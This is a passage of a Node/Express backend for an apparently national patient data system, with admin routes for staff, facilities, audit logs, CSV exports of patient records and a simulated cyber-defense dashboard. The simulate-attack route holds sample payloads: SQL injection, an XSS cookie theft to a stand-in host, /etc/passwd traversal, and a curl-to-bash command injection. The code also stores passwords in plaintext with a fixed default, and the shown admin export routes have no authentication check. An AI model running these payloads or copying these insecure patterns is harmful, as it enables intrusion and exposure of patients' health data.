      ORDER BY f.is_active DESC, f.type ASC, f.name ASC
    `).all();

    // Staff breakdown by role
    const staffByRole = db.prepare(`
      SELECT role, COUNT(*) as count FROM users WHERE is_active = 1 GROUP BY role ORDER BY count DESC
    `).all();

    // Top ICD-10 diagnoses
    const topDiagnoses = db.prepare(`
      SELECT icd10_code, condition_name, COUNT(*) as count
      FROM diagnoses GROUP BY icd10_code ORDER BY count DESC LIMIT 8
    `).all();

    // Encounter trend by encounter type
    const encountersByType = db.prepare(`
      SELECT encounter_type, COUNT(*) as count FROM encounters GROUP BY encounter_type
    `).all();

    // Referral status breakdown
    const referralsByStatus = db.prepare(`
      SELECT status, COUNT(*) as count FROM referrals GROUP BY status
    `).all();

    res.json({
      kpis: {
        totalPatients, faydaVerified,
        faydaRate: totalPatients > 0 ? Math.round((faydaVerified / totalPatients) * 100) : 0,
        totalEncounters, activeAdmissions, pendingReferrals,
        activeRx, pendingLabs, pendingDups, breakGlassCount,
        totalStaff, totalFacilities, auditEventsToday
      },
      facilities,
      staffByRole,
      topDiagnoses,
      encountersByType,
      referralsByStatus,
      recentAudit
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/users — List all system users with facility info
app.get('/api/admin/users', (req, res) => {
  try {
    const users = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.professional_id, u.email, u.phone,
             u.is_active, f.name as facility_name, f.code as facility_code, f.region as facility_region
      FROM users u
      LEFT JOIN facilities f ON u.facility_id = f.id
      ORDER BY u.is_active DESC, u.role ASC, u.full_name ASC
    `).all();
    res.json(users);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/users — Create a new staff account
app.post('/api/admin/users', (req, res) => {
  try {
    const { username, full_name, role, facility_id, professional_id, email, phone } = req.body;
    if (!username || !full_name || !role) return res.status(400).json({ error: 'username, full_name, and role are required.' });
    const id = 'USR-' + crypto.randomUUID().slice(0, 8).toUpperCase();
    db.prepare(`
      INSERT INTO users (id, username, password_hash, full_name, role, facility_id, professional_id, email, phone, is_active)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 1)
    `).run(id, username.trim(), 'npdms2026', full_name.trim(), role, facility_id || null, professional_id || null, email || null, phone || null);
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', facility_id || 'SYS', null, 'CREATE_USER', 'USER', `Created new staff account: ${full_name} (${role})`);
    res.json({ success: true, id, message: `Staff account for ${full_name} created successfully.` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PUT /api/admin/users/:id — Update or toggle user active status
app.put('/api/admin/users/:id', (req, res) => {
  try {
    const user = db.prepare('SELECT * FROM users WHERE id = ?').get(req.params.id);
    if (!user) return res.status(404).json({ error: 'User not found.' });
    const { full_name, role, facility_id, email, phone, is_active } = req.body;
    db.prepare(`
      UPDATE users SET
        full_name = COALESCE(?, full_name),
        role = COALESCE(?, role),
        facility_id = COALESCE(?, facility_id),
        email = COALESCE(?, email),
        phone = COALESCE(?, phone),
        is_active = COALESCE(?, is_active)
      WHERE id = ?
    `).run(full_name || null, role || null, facility_id || null, email || null, phone || null, is_active !== undefined ? (is_active ? 1 : 0) : null, req.params.id);
    const action = is_active === false ? 'DEACTIVATE_USER' : 'UPDATE_USER';
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'SYS', null, action, 'USER', `Updated staff: ${user.full_name}`);
    res.json({ success: true, message: `User ${user.full_name} updated.` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PUT /api/admin/facilities/:id — Toggle facility active status or update details
app.put('/api/admin/facilities/:id', (req, res) => {
  try {
    const fac = db.prepare('SELECT * FROM facilities WHERE id = ?').get(req.params.id);
    if (!fac) return res.status(404).json({ error: 'Facility not found.' });
    const { is_active, fayda_connected, nhdis_connected, bed_capacity, director_name } = req.body;
    db.prepare(`
      UPDATE facilities SET
        is_active = COALESCE(?, is_active),
        fayda_connected = COALESCE(?, fayda_connected),
        nhdis_connected = COALESCE(?, nhdis_connected),
        bed_capacity = COALESCE(?, bed_capacity),
        director_name = COALESCE(?, director_name)
      WHERE id = ?
    `).run(
      is_active !== undefined ? (is_active ? 1 : 0) : null,
      fayda_connected !== undefined ? (fayda_connected ? 1 : 0) : null,
      nhdis_connected !== undefined ? (nhdis_connected ? 1 : 0) : null,
      bed_capacity || null, director_name || null,
      req.params.id
    );
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', req.params.id, null, 'UPDATE_FACILITY', 'FACILITY', `Updated facility: ${fac.name}`);
    res.json({ success: true, message: `${fac.name} updated.` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/audit-logs — Full audit log export with filters
app.get('/api/admin/audit-logs', (req, res) => {
  try {
    const { action, facility_id, limit = 100, offset = 0 } = req.query;
    let sql = `
      SELECT id, user_id, user_name, user_role, facility_id, patient_id,
             action, resource_type, justification, ip_address, created_at
      FROM audit_logs WHERE 1=1
    `;
    const params = [];
    if (action) { sql += ' AND action = ?'; params.push(action); }
    if (facility_id) { sql += ' AND facility_id = ?'; params.push(facility_id); }
    sql += ' ORDER BY created_at DESC LIMIT ? OFFSET ?';
    params.push(Number(limit), Number(offset));
    const logs = db.prepare(sql).all(...params);
    const total = db.prepare('SELECT COUNT(*) as c FROM audit_logs').get().c;
    res.json({ logs, total });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/system-health — Runtime & DB health metrics
app.get('/api/admin/system-health', (req, res) => {
  try {
    const dbSize = db.prepare('SELECT page_count * page_size as size FROM pragma_page_count(), pragma_page_size()').get();
    const tableStats = ['patients','encounters','users','facilities','prescriptions','lab_investigations','referrals','admissions','audit_logs','appointments']
      .map(t => ({ table: t, rows: db.prepare(`SELECT COUNT(*) as c FROM ${t}`).get().c }));
    res.json({
      status: 'OPERATIONAL',
      uptime_seconds: Math.floor(process.uptime()),
      node_version: process.version,
      memory_mb: Math.round(process.memoryUsage().heapUsed / 1024 / 1024),
      db_size_bytes: dbSize?.size || 0,
      tableStats,
      timestamp: new Date().toISOString()
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/facilities — Register a new healthcare facility to the network
app.post('/api/admin/facilities', (req, res) => {
  try {
    const { name, code, type, region, zone, woreda, phone, email, bed_capacity, director_name } = req.body;
    if (!name || !code || !type || !region || !zone || !woreda) {
      return res.status(400).json({ error: 'name, code, type, region, zone, and woreda are required.' });
    }
    const existing = db.prepare('SELECT id FROM facilities WHERE code = ?').get(code);
    if (existing) return res.status(409).json({ error: `Facility code "${code}" is already registered in the NPDMS network.` });
    const id = 'FAC-' + code.toUpperCase();
    db.prepare(`
      INSERT INTO facilities (id, name, code, type, region, zone, woreda, phone, email, bed_capacity, director_name, fayda_connected, nhdis_connected, is_active, joined_at)
      VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 1, 1, 1, datetime('now'))
    `).run(id, name.trim(), code.trim().toUpperCase(), type, region, zone, woreda, phone || null, email || null, bed_capacity || 0, director_name || null);
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', id, null, 'CREATE_FACILITY', 'FACILITY', `Registered new facility: ${name} (${code})`);
    res.json({ success: true, id, message: `${name} has been registered and connected to the NPDMS Health Spine.` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PUT /api/admin/users/:id/reset-password — Admin password reset
app.put('/api/admin/users/:id/reset-password', (req, res) => {
  try {
    const user = db.prepare('SELECT * FROM users WHERE id = ?').get(req.params.id);
    if (!user) return res.status(404).json({ error: 'User not found.' });
    const tempPass = 'NPDMS-' + Math.random().toString(36).slice(2, 8).toUpperCase();
    db.prepare('UPDATE users SET password_hash = ? WHERE id = ?').run(tempPass, req.params.id);
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', user.facility_id || 'SYS', null, 'RESET_PASSWORD', 'USER', `Password reset for: ${user.full_name}`);
    res.json({ success: true, temporary_password: tempPass, message: `Password for ${user.full_name} has been reset. Temporary password: ${tempPass}` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/alerts — System-wide critical alerts (including National Cyber Defense Sentinel Alerts)
app.get('/api/admin/alerts', (req, res) => {
  try {
    const alerts = [];

    // 0. NATIONAL CYBER DEFENSE: Check for intercepted cyber attacks in last 24h
    try {
      const recentThreats = db.prepare(`
        SELECT COUNT(*) as c, threat_type, source_ip
        FROM security_threats
        WHERE created_at >= datetime('now', '-24 hours')
        GROUP BY threat_type
      `).all();

      recentThreats.forEach(t => {
        alerts.push({
          severity: 'CRITICAL',
          type: 'CYBER_ATTACK',
          threat_type: t.threat_type,
          title: `🛡️ CYBER DEFENSE ALERT: ${t.c} ${t.threat_type.replace(/_/g, ' ')} Attempt${t.c > 1 ? 's' : ''} Intercepted`,
          description: `The National Cyber Defense Sentinel successfully intercepted and neutralized unauthorized attacks targeting national health data. Offending IPs quarantined.`,
          count: t.c
        });
      });
    } catch (_) {}

    // Break-glass events in last 24h
    const breakGlass24h = db.prepare("SELECT COUNT(*) as c FROM audit_logs WHERE action = 'BREAK_GLASS' AND created_at >= datetime('now', '-24 hours')").get().c;
    if (breakGlass24h > 0) alerts.push({ severity: 'CRITICAL', type: 'BREAK_GLASS', title: `${breakGlass24h} Emergency Break-Glass Access${breakGlass24h > 1 ? 'es' : ''} in Last 24h`, description: 'Unauthorized or emergency record access detected. Review audit trail immediately.', count: breakGlass24h });
    // Pending duplicate reviews
    const pendingDups = db.prepare("SELECT COUNT(*) as c FROM duplicate_reviews WHERE status = 'PENDING_REVIEW'").get().c;
    if (pendingDups > 0) alerts.push({ severity: 'WARNING', type: 'DUPLICATE', title: `${pendingDups} Unresolved Duplicate Patient Record${pendingDups > 1 ? 's' : ''}`, description: 'Potential duplicate patient registrations require administrative review and merge decision.', count: pendingDups });
    // Pending lab orders older than 2 days
    const staleLabs = db.prepare("SELECT COUNT(*) as c FROM lab_investigations WHERE status = 'ORDERED' AND ordered_at <= datetime('now', '-2 days')").get().c;
    if (staleLabs > 0) alerts.push({ severity: 'WARNING', type: 'STALE_LABS', title: `${staleLabs} Overdue Lab Investigation${staleLabs > 1 ? 's' : ''}`, description: 'Laboratory orders pending for more than 48 hours without results.', count: staleLabs });
    // Pending referrals
    const pendingRefs = db.prepare("SELECT COUNT(*) as c FROM referrals WHERE status = 'PENDING'").get().c;
    if (pendingRefs > 0) alerts.push({ severity: 'INFO', type: 'REFERRAL', title: `${pendingRefs} Pending Inter-Facility Referral${pendingRefs > 1 ? 's' : ''}`, description: 'Referrals awaiting acceptance by receiving facilities.', count: pendingRefs });
    // Blood bank critical levels
    try {
      const criticalBlood = db.prepare("SELECT blood_group, SUM(units_available) as total FROM blood_inventory GROUP BY blood_group HAVING total <= 2").all();
      criticalBlood.forEach(b => {
        alerts.push({ severity: 'CRITICAL', type: 'BLOOD_BANK', title: `Critical Blood Supply: ${b.blood_group} (${b.total} unit${b.total !== 1 ? 's' : ''})`, description: `National supply of ${b.blood_group} blood is critically low across all facilities.`, count: b.total });
      });
    } catch (_) {}
    // Deactivated staff still appearing in recent encounters
    const inactiveStaff = db.prepare("SELECT COUNT(*) as c FROM users WHERE is_active = 0").get().c;
    if (inactiveStaff > 0) alerts.push({ severity: 'INFO', type: 'STAFF', title: `${inactiveStaff} Deactivated Staff Account${inactiveStaff > 1 ? 's' : ''}`, description: 'Staff accounts that have been suspended from the NPDMS system.', count: inactiveStaff });
    // All clear
    if (alerts.length === 0) alerts.push({ severity: 'OK', type: 'SYSTEM', title: 'All Systems Operational', description: 'No critical alerts. All facilities connected and operating normally.', count: 0 });
    res.json({ alerts, generated_at: new Date().toISOString() });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// =============================================================
// NATIONAL CYBER DEFENSE & THREAT SENTINEL GOVERNANCE API
// =============================================================

// =============================================================
// SMS GATEWAY ADMIN API
// =============================================================

// GET /api/admin/sms/logs — recent SMS delivery history
app.get('/api/admin/sms/logs', (req, res) => {
  try {
    const limit = parseInt(req.query.limit) || 100;
    const type  = req.query.type || null;

    // Try DB first
    let rows = [];
    try {
      let sql = 'SELECT * FROM sms_logs ORDER BY created_at DESC LIMIT ?';
      const params = [limit];
      if (type) {
        sql = 'SELECT * FROM sms_logs WHERE type = ? ORDER BY created_at DESC LIMIT ?';
        params.unshift(type);
      }
      rows = db.prepare(sql).all(...params);
    } catch (_) {
      // Fall back to in-memory log
      rows = getSmsLogs().slice(0, limit);
      if (type) rows = rows.filter(r => r.type === type);
    }

    const total   = rows.length;
    const sent    = rows.filter(r => r.status === 'Success' || r.status === 'SIMULATED').length;
    const failed  = rows.filter(r => r.status === 'FAILED').length;
    const simulated = rows.filter(r => r.simulated || r.status === 'SIMULATED').length;

    res.json({
      summary: { total, sent, failed, simulated, real: sent - simulated },
      mode: (process.env.AT_USERNAME && process.env.AT_API_KEY) ? 'REAL_GATEWAY' : 'SIMULATION',
      logs: rows
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/sms/test — send a test SMS (admin only)
app.post('/api/admin/sms/test', async (req, res) => {
  const { phone, message } = req.body;
  if (!phone) return res.status(400).json({ error: 'phone is required' });
  const { sendSms } = require('./sms');
  const result = await sendSms(phone, message || 'NPDMS-MOH: Test SMS from National Patient Data Management System. System operational. ✓', { type: 'GENERAL' });
  res.json(result);
});

// GET /api/admin/security/overview — Complete cyber defense situational report
app.get('/api/admin/security/overview', (req, res) => {
  try {
    const totalThreats = db.prepare('SELECT COUNT(*) as c FROM security_threats').get().c;
    const threatsToday = db.prepare("SELECT COUNT(*) as c FROM security_threats WHERE created_at >= datetime('now', '-24 hours')").get().c;
    const criticalThreats = db.prepare("SELECT COUNT(*) as c FROM security_threats WHERE severity = 'CRITICAL'").get().c;
    
    // Breakdown by threat type
    const byType = db.prepare(`
      SELECT threat_type, COUNT(*) as count, MAX(created_at) as last_seen
      FROM security_threats
      GROUP BY threat_type
      ORDER BY count DESC
    `).all();

    // Recent threat logs
    const recentThreats = db.prepare(`
      SELECT id, threat_type, severity, source_ip, endpoint, method, payload_snippet, action_taken, created_at
      FROM security_threats
      ORDER BY created_at DESC
      LIMIT 25
    `).all();

    // List of active quarantined IPs
    const activeQuarantined = [];
    const now = Date.now();
    for (const [ip, expiry] of quarantinedIPs.entries()) {
      if (now < expiry) {
        activeQuarantined.push({ ip, expires_in_seconds: Math.ceil((expiry - now) / 1000) });
      } else {
        quarantinedIPs.delete(ip);
      }
    }

    const threatLevel = threatsToday > 5 ? 'ELEVATED' : threatsToday > 0 ? 'WARNING' : 'DEFCON_1_OPTIMAL';
    const securityScore = Math.max(85, 100 - (threatsToday * 2));

    res.json({
      security_score: securityScore,
      threat_level: threatLevel,
      status: 'SHIELD_ACTIVE',
      total_threats_blocked: totalThreats,
      threats_blocked_24h: threatsToday,
      critical_threats: criticalThreats,
      by_type: byType,
      quarantined_ips: activeQuarantined,
      quarantined_count: activeQuarantined.length,
      active_defenses: [
        { name: 'SQL Injection Sentinel', status: 'ACTIVE', description: 'Guards against database extraction & tampering across all hospital nodes' },
        { name: 'Cross-Site Scripting (XSS) Sanitizer', status: 'ACTIVE', description: 'Blocks malicious JavaScript, SVG payloads, and cookie hijack scripts' },
        { name: 'Path Traversal & LFI Barrier', status: 'ACTIVE', description: 'Prevents unauthorized filesystem access to national server infrastructure' },
        { name: 'Brute-Force & Credential Guard', status: 'ACTIVE', description: 'Rate-limits auth attempts and quarantines malicious IP actors' },
        { name: 'Spine Cryptographic Data Integrity', status: 'ACTIVE', description: 'Enforces end-to-end tokenization and audit logging for national health records' },
        { name: 'Fayda National ID Sentinel', status: 'ACTIVE', description: 'Cross-validates biometric and digital identity tokens across facilities' }
      ],
      recent_threats: recentThreats,
      live_announcements: activeThreatBroadcasts.slice(0, 10),
      timestamp: new Date().toISOString()
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/security/threats — Detailed threat audit log
app.get('/api/admin/security/threats', (req, res) => {
  try {
    const { type, severity, limit = 50, offset = 0 } = req.query;
    let sql = 'SELECT * FROM security_threats';
    const params = [];
    const conditions = [];

    if (type) {
      conditions.push('threat_type = ?');
      params.push(type);
    }
    if (severity) {
      conditions.push('severity = ?');
      params.push(severity);
    }

    if (conditions.length > 0) {
      sql += ' WHERE ' + conditions.join(' AND ');
    }
    sql += ' ORDER BY created_at DESC LIMIT ? OFFSET ?';
    params.push(parseInt(limit), parseInt(offset));

    const threats = db.prepare(sql).all(...params);
    const total = db.prepare('SELECT COUNT(*) as c FROM security_threats').get().c;

    res.json({ threats, total, limit: parseInt(limit), offset: parseInt(offset) });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/security/simulate-attack — Live Attack Simulation for Governance Testing
// Allows administrators to trigger and test defense reaction & announcement mechanisms
app.post('/api/admin/security/simulate-attack', (req, res) => {
  try {
    const { attack_type = 'SQL_INJECTION', custom_payload } = req.body;
    const clientIp = req.ip || req.headers['x-forwarded-for'] || '196.188.120.44'; // Sample public IP

    const attackMap = {
      SQL_INJECTION: {
        snippet: custom_payload || "' UNION SELECT id, npdms_id, fayda_fin, password_hash FROM users WHERE '1'='1 --",
        endpoint: '/api/patients/ETH-NPDMS-2026-004128',
        method: 'GET'
      },
      XSS_PAYLOAD: {
        snippet: custom_payload || '<script>fetch("https://attacker-c2.net/steal?cookie="+document.cookie)</script>',
        endpoint: '/api/clinical-notes',
        method: 'POST'
      },
      PATH_TRAVERSAL: {
        snippet: custom_payload || '../../../../etc/passwd',
        endpoint: '/api/documents/download',
        method: 'GET'
      },
      COMMAND_INJECTION: {
        snippet: custom_payload || '; curl -s https://malicious-server.net/payload.sh | bash;',
        endpoint: '/api/system/export',
        method: 'POST'
      },
      BRUTE_FORCE: {
        snippet: custom_payload || 'Credential Stuffing: 45 rapid failed login attempts for admin/doctor accounts',
        endpoint: '/api/auth/login',
        method: 'POST'
      },
      UNAUTHORIZED_ACCESS: {
        snippet: custom_payload || 'Unauthorized access attempt to National Spine Patient Vault without Fayda OTP token',
        endpoint: '/api/admin/export/patients',
        method: 'GET'
      }
    };

    const target = attackMap[attack_type] || attackMap.SQL_INJECTION;

    const incidentId = broadcastThreatToGovernance({
      threat_type: attack_type,
      severity: 'CRITICAL',
      source_ip: clientIp,
      endpoint: target.endpoint,
      method: target.method,
      user_agent: 'AttackSim/2.0 (Security Governance Penetration Test)',
      payload_snippet: target.snippet,
      action_taken: 'BLOCKED_403'
    });

    res.json({
      success: true,
      simulated: true,
      incident_id: incidentId,
      threat_type: attack_type,
      action_taken: 'BLOCKED_403',
      defense_reaction: 'ATTACK_NEUTRALIZED_AND_ANNOUNCED',
      message: `Test attack [${attack_type}] intercepted by National Cyber Defense Sentinel. Incident ${incidentId} logged and announced to System Governance Console.`
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/security/unban-ip — Remove an IP from quarantine
app.post('/api/admin/security/unban-ip', (req, res) => {
  try {
    const { ip } = req.body;
    if (!ip) return res.status(400).json({ error: 'IP address is required.' });
    const had = quarantinedIPs.has(ip);
    quarantinedIPs.delete(ip);
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'FAC-MOH-HQ', null, 'SECURITY_MGMT', 'IP_UNBAN', `Administrator released IP ${ip} from cyber quarantine`);
    res.json({ success: true, message: `IP ${ip} has been released from quarantine.`, unbanned: had });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/admin/security/clear-announcements — Clear active announcement queue
app.post('/api/admin/security/clear-announcements', (req, res) => {
  try {
    activeThreatBroadcasts.length = 0;
    res.json({ success: true, message: 'Active governance threat announcements cleared.' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/recent-logins — Activity monitor: recent login sessions
app.get('/api/admin/recent-logins', (req, res) => {
  try {
    const logins = db.prepare(`
      SELECT user_name, user_role, facility_id, ip_address, created_at, justification
      FROM audit_logs
      WHERE action IN ('USER_LOGIN', 'FAYDA_OTP_LOGIN')
      ORDER BY created_at DESC
      LIMIT 25
    `).all();
    res.json(logins);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/export/patients — CSV export of patient registry
app.get('/api/admin/export/patients', (req, res) => {
  try {
    const patients = db.prepare(`
      SELECT p.npdms_id, p.fayda_fin, p.fayda_status, p.first_name, p.father_name, p.grandfather_name,
             p.date_of_birth, p.gender, p.phone_number, p.region, p.zone_woreda, p.blood_type,
             f.name as registered_facility, p.created_at
      FROM patients p LEFT JOIN facilities f ON p.created_facility_id = f.id
      ORDER BY p.created_at DESC
    `).all();
    const headers = ['NPDMS ID','Fayda FIN','Fayda Status','First Name','Father Name','Grandfather Name','DOB','Gender','Phone','Region','Zone/Woreda','Blood Type','Registered Facility','Created At'];
    const csvRows = [headers.join(',')];
    patients.forEach(p => {
      csvRows.push([p.npdms_id, p.fayda_fin||'', p.fayda_status, p.first_name, p.father_name, p.grandfather_name, p.date_of_birth, p.gender, p.phone_number||'', p.region, p.zone_woreda, p.blood_type||'', p.registered_facility||'', p.created_at].map(v => `"${(v||'').toString().replace(/"/g,'""')}"`).join(','));
    });
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'SYS', null, 'EXPORT_CSV', 'PATIENT_REGISTRY', `Exported ${patients.length} patient records as CSV`);
    res.setHeader('Content-Type', 'text/csv');
    res.setHeader('Content-Disposition', `attachment; filename="NPDMS_Patient_Registry_${new Date().toISOString().slice(0,10)}.csv"`);
    res.send(csvRows.join('\n'));
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/export/audit — CSV export of audit trail
app.get('/api/admin/export/audit', (req, res) => {
  try {
    const logs = db.prepare(`
      SELECT id, user_id, user_name, user_role, facility_id, patient_id, action, resource_type, justification, ip_address, created_at
      FROM audit_logs ORDER BY created_at DESC
    `).all();
    const headers = ['Audit ID','User ID','User Name','User Role','Facility','Patient ID','Action','Resource Type','Justification','IP Address','Timestamp'];
    const csvRows = [headers.join(',')];
    logs.forEach(l => {
      csvRows.push([l.id, l.user_id, l.user_name, l.user_role, l.facility_id, l.patient_id||'', l.action, l.resource_type, l.justification||'', l.ip_address||'', l.created_at].map(v => `"${(v||'').toString().replace(/"/g,'""')}"`).join(','));
    });
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'SYS', null, 'EXPORT_CSV', 'AUDIT_TRAIL', `Exported ${logs.length} audit log records as CSV`);
    res.setHeader('Content-Type', 'text/csv');
    res.setHeader('Content-Disposition', `attachment; filename="NPDMS_Audit_Trail_${new Date().toISOString().slice(0,10)}.csv"`);
    res.send(csvRows.join('\n'));
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/export/staff — CSV export of staff directory
app.get('/api/admin/export/staff', (req, res) => {
  try {
    const users = db.prepare(`
      SELECT u.id, u.username, u.full_name, u.role, u.professional_id, u.email, u.phone, u.is_active,
             f.name as facility_name, f.code as facility_code
      FROM users u LEFT JOIN facilities f ON u.facility_id = f.id
      ORDER BY u.full_name ASC
    `).all();
    const headers = ['User ID','Username','Full Name','Role','Professional ID','Email','Phone','Active','Facility','Facility Code'];
    const csvRows = [headers.join(',')];
    users.forEach(u => {
      csvRows.push([u.id, u.username, u.full_name, u.role, u.professional_id||'', u.email||'', u.phone||'', u.is_active ? 'Yes' : 'No', u.facility_name||'', u.facility_code||''].map(v => `"${(v||'').toString().replace(/"/g,'""')}"`).join(','));
    });
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'SYS', null, 'EXPORT_CSV', 'STAFF_DIRECTORY', `Exported ${users.length} staff records as CSV`);
    res.setHeader('Content-Type', 'text/csv');
    res.setHeader('Content-Disposition', `attachment; filename="NPDMS_Staff_Directory_${new Date().toISOString().slice(0,10)}.csv"`);
    res.send(csvRows.join('\n'));
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// =============================================================
// STEP 4 — PostgreSQL Migration: DB Health Check Endpoint
// =============================================================
app.get('/api/admin/database/status', (req, res) => {
  const isPostgres = !!process.env.DATABASE_URL;
  const mode       = isPostgres ? 'POSTGRESQL_PRODUCTION' : 'SQLITE_LOCAL_DEV';
  try {
    const counts = {
      patients:  db.prepare('SELECT COUNT(*) as c FROM patients').get().c,
      users:     db.prepare('SELECT COUNT(*) as c FROM users').get().c,
      facilities:db.prepare('SELECT COUNT(*) as c FROM facilities').get().c,
      encounters:db.prepare('SELECT COUNT(*) as c FROM encounters').get().c,
      audit_logs:db.prepare('SELECT COUNT(*) as c FROM audit_logs').get().c,
    };
    res.json({
      mode,
      status: 'CONNECTED',
      engine: isPostgres ? 'PostgreSQL 14+ (Neon Serverless)' : 'SQLite (node:sqlite)',
      database_url_set: isPostgres,
      schema_version: '2026-11-21',
      record_counts: counts,
      migration_guide: 'Set DATABASE_URL env var to your Neon/Supabase connection string to activate PostgreSQL mode.',
      schema_file: '/backend/schema-postgres.sql'
    });
  } catch (err) {
    res.status(500).json({ mode, status: 'ERROR', error: err.message });
  }
});

// =============================================================
// STEP 5 — DHIS2 / NHDIS Interoperability Export
// =============================================================

// GET /api/admin/export/dhis2 — DHIS2 aggregate data value set (JSON)
app.get('/api/admin/export/dhis2', (req, res) => {
  try {
    const period = req.query.period || new Date().toISOString().slice(0, 7).replace('-', ''); // e.g. 202611

    // Aggregate patient counts by region
    const byRegion = db.prepare(`
      SELECT region, COUNT(*) as patients,
             SUM(CASE WHEN gender = 'FEMALE' THEN 1 ELSE 0 END) as female_patients,
             SUM(CASE WHEN gender = 'MALE' THEN 1 ELSE 0 END) as male_patients
      FROM patients GROUP BY region ORDER BY patients DESC
    `).all();

    // Encounter counts by facility
    const byFacility = db.prepare(`
      SELECT f.name as facility_name, f.code as facility_code, f.region,
             COUNT(e.id) as encounters,
             SUM(CASE WHEN e.encounter_type = 'OUTPATIENT' THEN 1 ELSE 0 END) as outpatient,
             SUM(CASE WHEN e.encounter_type = 'INPATIENT' THEN 1 ELSE 0 END) as inpatient,
             SUM(CASE WHEN e.encounter_type = 'EMERGENCY' THEN 1 ELSE 0 END) as emergency
      FROM encounters e JOIN facilities f ON e.facility_id = f.id
      GROUP BY f.id, f.name, f.code, f.region ORDER BY encounters DESC
    `).all();

    // Build DHIS2 aggregate dataValueSet payload
    const dataValues = [];

    // Mandatory DHIS2 data elements (use real UIDs from your DHIS2 instance)
    byRegion.forEach(r => {
      const orgUnitCode = `ET_${r.region.toUpperCase().replace(/\s+/g, '_').slice(0, 15)}`;
      dataValues.push(
        { dataElement: 'npdms_total_patients',  period, orgUnit: orgUnitCode, value: r.patients },
        { dataElement: 'npdms_female_patients', period, orgUnit: orgUnitCode, value: r.female_patients },
        { dataElement: 'npdms_male_patients',   period, orgUnit: orgUnitCode, value: r.male_patients }
      );
    });

    byFacility.forEach(f => {
      const orgUnit = `ET_FAC_${f.facility_code}`;
      dataValues.push(
        { dataElement: 'npdms_outpatient_encounters', period, orgUnit, value: f.outpatient || 0 },
        { dataElement: 'npdms_inpatient_encounters',  period, orgUnit, value: f.inpatient  || 0 },
        { dataElement: 'npdms_emergency_encounters',  period, orgUnit, value: f.emergency  || 0 }
      );
    });

    // Record audit
    recordAudit('SYS-ADMIN', 'System Administrator', 'SYSTEM_ADMIN', 'SYS', null, 'EXPORT_DHIS2', 'DHIS2_AGGREGATE_EXPORT', `DHIS2 aggregate export generated for period ${period}`);

    res.json({
      dataValueSet: {
        dataSet: 'NPDMS_National_Health_Indicators',
        completeDate: new Date().toISOString().slice(0, 10),
        period,
        orgUnit: 'ET_MOH',
        attributeOptionCombo: 'default',
        dataValues
      },
      meta: {
        generated_at: new Date().toISOString(),
        period,
        region_count: byRegion.length,
        facility_count: byFacility.length,
        data_value_count: dataValues.length,
        format: 'DHIS2_ADX_v2.4',
        source: 'FDRE Ministry of Health — NPDMS National Spine',
        note: 'Replace dataElement UIDs with your DHIS2 instance UIDs before importing.'
      }
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/admin/export/dhis2/csv — flat CSV for DHIS2 Importer UI
app.get('/api/admin/export/dhis2/csv', (req, res) => {
  try {
    const period = req.query.period || new Date().toISOString().slice(0, 7).replace('-', '');
    const byRegion = db.prepare(`
      SELECT region, COUNT(*) as patients,
             SUM(CASE WHEN gender = 'FEMALE' THEN 1 ELSE 0 END) as female_patients,
             SUM(CASE WHEN gender = 'MALE' THEN 1 ELSE 0 END) as male_patients
      FROM patients GROUP BY region
    `).all();

    const csvRows = ['dataelement,period,orgunit,categoryoptioncombo,attributeoptioncombo,value'];
    byRegion.forEach(r => {
      const orgUnit = `ET_${r.region.toUpperCase().replace(/\s+/g, '_').slice(0, 15)}`;
      csvRows.push(`npdms_total_patients,${period},${orgUnit},default,default,${r.patients}`);
      csvRows.push(`npdms_female_patients,${period},${orgUnit},default,default,${r.female_patients}`);
      csvRows.push(`npdms_male_patients,${period},${orgUnit},default,default,${r.male_patients}`);
    });

    res.setHeader('Content-Type', 'text/csv');
    res.setHeader('Content-Disposition', `attachment; filename="NPDMS_DHIS2_Export_${period}.csv"`);
    res.send(csvRows.join('\n'));
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// =====================================================================
// BACKGROUND HEALTH MONITORING & SENTINEL TELEMETRY APIS
// =====================================================================

// GET /api/admin/health-sentinel/status — Run/Get all health background telemetry
app.get('/api/admin/health-sentinel/status', async (req, res) => {
  try {
    const report = await runAllHealthJobs();
    res.json(report);
  } catch (err) {
